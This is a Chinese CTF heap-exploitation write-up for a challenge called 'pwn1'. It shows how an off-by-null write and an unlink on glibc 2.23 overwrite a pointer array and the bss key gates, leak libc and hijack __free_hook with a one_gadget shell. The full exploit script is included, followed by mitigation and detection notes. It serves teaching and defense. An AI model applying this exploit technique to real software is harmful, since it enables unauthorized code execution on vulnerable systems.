---
id: binary-pwn-heap-pwn1-offbynull-unlink-heap-array-slot-key-gate-freehook-onegadget
title: off-by-null + unlink 把 heap[32] 指针改到堆指针数组前 0x18（pwn1）：0xf8 大小一次写入覆盖 heap[29..32] 与 bss key1/key2 解锁 edit/puts，三槽同指一地址反复改写，puts 泄 free 后 __free_hook 打 onegadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: offbynull-unlink-heap-array-slot-key-gate-freehook-onegadget
tags:
- pwn
- heap
- unlink
- off-by-null
- fake-chunk
- bss-overwrite
- heap-leak
- libc-leak
- free-hook
- onegadget
- glibc-2.23
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:26:03+08:00'
  notes: 已对照原文与 31-46 截图核对：ma/fr/ed/sh 门控（key1/key2）、bss 布局（len 0x602060、heap 0x6020e0、key2 0x6022b8、key1 0x6022bc）、0xf8 尺寸、off-by-null 清 chunk1 size、unlink 使 heap[32]=0x6021c8、三槽同指、free_hook onegadget 均一致；已澄清 key2 偏移表述。原文未标注受影响版本。
url: /docs/binary/pwn/heap/binary-pwn-heap-pwn1-offbynull-unlink-heap-array-slot-key-gate-freehook-onegadget/
draft: false
kb_aliases:
- pwn1 unlink
- off by null unlink
- unlink 改 heap 指针数组
- key1 key2 覆盖
- 三地址写同一处
- heap[32] 指针劫持
- free_hook onegadget
---

## 一句话结论

Full RELRO、No PIE 的 33 槽堆菜单题里，edit 结尾 `v0[read(0,heap[i],len[i])] = 0` 多写一个 NUL（off-by-null）且受 bss `key1`（edit 最多 2 次）和 `key2`（puts 开关）门控；在 0xf8 的 chunk32 用户区伪造 `size=0xf1` 的 chunk（fd/bk 取 `0x6021e0-0x18`/`-0x10`，`0x6021e0` 是 heap[32] 指针槽），用 off-by-null 清 chunk1 的 PREV_INUSE 后 `free(1)` 触发向后合并 unlink：`heap[32]` 变成 `0x6021c8`（=数组前 0x18 = heap[29] 槽）；随后一次 `edit(32, …)` 从 heap[29] 起写 0xf8 字节，把 heap[29]~heap[31] 都写成 `0x6021e0`、`heap[32]=free@got`，并在 chunk32 地址（0x6021e0）起 0xd8 偏移（即从 heap[29] 槽起 0xf0 偏移）处把 `key2` 覆盖成 1（`key1` 同时被清零）解锁 puts/重置 edit 计数；`puts(32)` 泄 free 地址 → 算出 onegadget / `__free_hook`，再借 heap[29]=0x6021e0 的「三槽同指」用 `edit(31,…)` 把 heap[32] 改成 `__free_hook`、`edit(32,…)` 写 onegadget，`free(0)` 起 shell。

## 原理

- **题目形状**：checksec 为 Full RELRO、Canary、NX、No PIE。菜单 ma()（malloc 下标 0~32、size 只能 0x80~0x100、打印 `gift: %lx` 给出堆地址）、fr()（free 后置空指针 `heap[v1]=0`，没有 UAF）、ed()（`if (key1==2) exit(0)` 最多编辑 2 次；`v0[read(0,heap[index],len[index])] = 0` → **off-by-null**；`++key1`）、sh()（`if (key2)` 才 `puts(heap[v1])`，否则 "only admin can use"）。
- **bss 布局**：`len[32]` 0x602060、`heap[32]` 0x6020e0（每槽 8 字节，heap[32] 槽 = 0x6021e0）、`key2` 0x6022b8、`key1` 0x6022bc（相邻，写 8 字节到 key2 会同时把 key1 覆盖成高 4 字节）。
- **off-by-null 布置**：malloc(0xf8) 的 chunk 实际 size 0x101。`edit(32, py)` 用满 0xf8 字节：py 开头 `p64(0)+p64(0xf1)` 在 heap[32] 用户区造 fake chunk（`size=0xf1`），`p64(FD)+p64(BK)` 其中 `FD=0x6021e0-0x18`、`BK=0x6021e0-0x10`（`*(0x6021e0)=heap[32]` 即 fake chunk 的地址 P，满足自指检查）；`.ljust(0xf0,'\0')` 后在偏移 0xf0 写 `p64(0xf0)` 作 chunk1 的 `prev_size`；写完 0xf8 字节后 `v0[0xf8]=0` 把 chunk1 的 size 低字节（原 0x101）清 0 → 0x100，PREV_INUSE 被清。
- **free(1) 触发 unlink**：向后合并按 prev_size=0xf0 回退到 heap[32] 用户区的 fake chunk，`unlink(P)` 校验 `FD->bk==P && BK->fd==P`（都等于 `*(0x6021e0)=P`）通过；写回使 `*(0x6021e0) = 0x6021c8` —— heap[32] 槽指向了 heap[29] 槽（0x6021e0-0x18）。
- **一次写入覆盖指针数组 + key**：`edit(32, py)` 此时从 0x6021c8 开始写 0xf8 字节：`p64(0x6021e0)*3` → heap[29]、heap[30]、heap[31] 都指向 0x6021e0（heap[32] 槽）；`p64(free_got)` → heap[32]=free@got；填充 0xd0（0x6021c8+0x20+0xd0 = 0x6022b8）后 `p64(1)` → **key2=1、key1=0**（「覆盖 bss 中的 key」：同时解锁 puts 并清空 edit 次数）。
- **三槽同指与泄露**：heap[29..31] 都等于 0x6021e0，意味着 edit(29)/edit(30)/edit(31) 实际都写 heap[32] 槽——「3 个地址写同一个地方」：`edit(31, p64(free_hook).ljust(0xf0,'\0')+p64(1))` 把 heap[32] 改指 `__free_hook`（同时再次把 key2 写 1）；`edit(32, p64(onegadget))` 写 `__free_hook`。
- **libc 泄露**：`puts(32)` 打印 heap[32]（=free@got）指向的 free 的 libc 地址 → `onegadget = free_addr - libc.symbols['free'] + 0x4526a`，`free_hook = free_addr - libc.symbols['free'] + libc.symbols['__free_hook']`。
- **收尾**：`free(0)` 触发 `__free_hook = onegadget`（原文截图在 0x6021c8/0x6021e0 处验证，随后 shell `ls`）。
- **为什么选 0xf8**：unlink 后编辑起点是 chunk29 槽（0x6021c8），到 key2 的 0x6022b8 是 0x18+0xd8=0xf0 字节，再加 8 字节 p64(1) → 需正好 0xf8 的 malloc 大小才能「一笔」把指针数组与 key 一起覆盖掉（第一个坑点）。

## 触发条件

- 程序 edit 在用户自定长度后多写一个 NUL（`buf[read_len]=0`），且 len 可由「malloc 请求大小」100% 填满到下个 chunk 头。
- 全局指针数组 `heap[]` 地址固定（No PIE），某一槽（heap[32]）里存着你伪造 chunk 的用户地址（满足 unlink 自指 `*(ptr)==P`）。
- 有全局控制变量（key/次数）与指针数组相邻，可被同一笔写入覆盖掉。
- glibc 旧版（unlink 无 prev_size/size 一致性校验；无 tcache 影响或已规避），Full RELRO 下 GOT 不可写 → 需 `__free_hook` 可写。

## 利用步骤

1. `checksec`：Full RELRO、Canary、NX、No PIE；反汇编确认 `ed()` 的 `v0[read(...)] = 0` 与 `key1==2`、`sh()` 的 `if (key2)`，bss 中 heap[ ]、len[ ]、key1、key2 相邻。
2. malloc 4 个 0xf8 块：`malloc(0,0xf8,'aaaa')`、`malloc(32,0xf8,'bbbb')`、`malloc(1,0xf8,'cccc')`、`malloc(31,0xf8,'dddd')`（index 32、31 可见且 heap[32] 槽地址 0x6021e0）。
3. 构造 `py = p64(0)+p64(0xf1)+p64(0x6021e0-0x18)+p64(0x6021e0-0x10)`，`.ljust(0xf0,'\0')`，`+= p64(0xf0)`；`edit(32,py)`（off-by-null 清 chunk1 size 0x101→0x100）；`free(1)` 触发 unlink，heap[32] 槽 → 0x6021c8。
4. `py = p64(0x6021e0)*3 + p64(free_got) + 'a'*0xD0 + p64(1)`；`edit(32,py)`：heap[29..31]=0x6021e0、heap[32]=free@got、key2=1、key1=0。
5. `puts(32)` → `free_addr = u64(ru('\x7f')[-6:].ljust(8,'\x00'))`；算 `onegadget`（free + 0x4526a）与 `free_hook`。
6. `pay = p64(free_hook).ljust(0xf0,'\x00') + p64(1); edit(31,pay)`（经 heap[31]=0x6021e0 写入 heap[32]=free_hook，并补回 key2=1）；`edit(32, p64(onegadget))` 写 `__free_hook`。
7. `free(0)` 触发 onegadget 起 shell（原文截图 `ls` 成功）。

## PoC

```python
# 原文 exp 关键片段（amd64, Full RELRO, No PIE）
malloc(0,  0xf8, 'aaaa')
malloc(32, 0xf8, 'bbbb')
malloc(1,  0xf8, 'cccc')
malloc(31, 0xf8, 'dddd')

free_got = elf.got['free']
ptr = 0x6021E0            # heap[32] 指针槽地址
FD, BK = ptr - 24, ptr - 16
py = p64(0) + p64(0xf1) + p64(FD) + p64(BK)
py = py.ljust(0xf0, '\x00') + p64(0xf0)
edit(32, py)               # 末尾 NUL 清 chunk1 size 低字节（off-by-null）
free(1)                    # unlink → heap[32] 槽 = 0x6021c8

py = p64(0x6021E0)*3 + p64(free_got) + 'a'*0xD0 + p64(1)
edit(32, py)               # heap[29..31]=0x6021e0, heap[32]=free_got, key2=1, key1=0
puts(32)
free_addr = u64(ru('\x7f')[-6:].ljust(8, '\x00'))
onegadget = free_addr - libc.symbols['free'] + 0x4526a
free_hook = free_addr - libc.symbols['free'] + libc.symbols['__free_hook']

pay = p64(free_hook).ljust(0xf0, '\x00') + p64(1)
edit(31, pay)              # heap[31]=0x6021e0 → heap[32]=free_hook 并重置 key2
edit(32, p64(onegadget))   # __free_hook = onegadget
free(0)                    # 触发
```

## 变体与关联

- 同 unlink 自指方法：[[binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget]]（堆溢出改 chunk 头）、[[binary-pwn-heap-fixed-malloc-fastbin-misalign-overlap-unlink-freehook-onegadget]]（fastbin 错位重叠）、[[binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system]]（off-by-one NUL + 描述指针槽）。
- off-by-null 类：[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]、[[binary-pwn-heap-glibc235-offby-null-unlink-chunks-array-stack-rop]]。
- 「中间题 step：借数组相邻全局变量的覆盖（key 门控）＋多指针同址反复写」是本题特色，可复用到其它「有 key/次数门控」的堆菜单题。
- 变体：最尾若 Full RELRO 也可改 `__malloc_hook`；若 `__free_hook` 被禁用可改 FSOP；三槽同址的想法也可用两个槽（edit(idx) 的指针槽同时是你想改的目的地）。
- 边界：需要 len 大小可被申请为 0xf8（否则算不清到 key2 的距离）；堆地址泄露依靠 ma() 的 `gift: %lx`（如题目去掉该打印需另找泄露）；glibc 需旧版本（无一致性校验）。

## 检测与防御

- 修复：edit 的读取长度用记录长度并写回时不越界（不做 `buf[read_len]=0` 这种 off-by-size 写）；指针数组与 key/计数器分开存放；free 后置空已有，仍需开启 PIE / 升级 glibc / 移走 `__free_hook`。
- 检测信号：`len[32]` 与 `heap[32]` 槽被写入 0x6021c8/0x6021e0 一类 bss 地址；key2 从 0 变 1 而被非预期改写；`heap[29..31]` 三个槽同时等于同一地址；`__free_hook` 被写 libc one_gadget 偏移。
- 加固：对整个 bss 数组做边界/指针合法性检查；Full RELRO + 升级后 `__free_hook` 移除；`malloc_printerr` 告警 "corrupted double-linked list"；对 key 校验做独立变量避免 8 字节写入连坐。
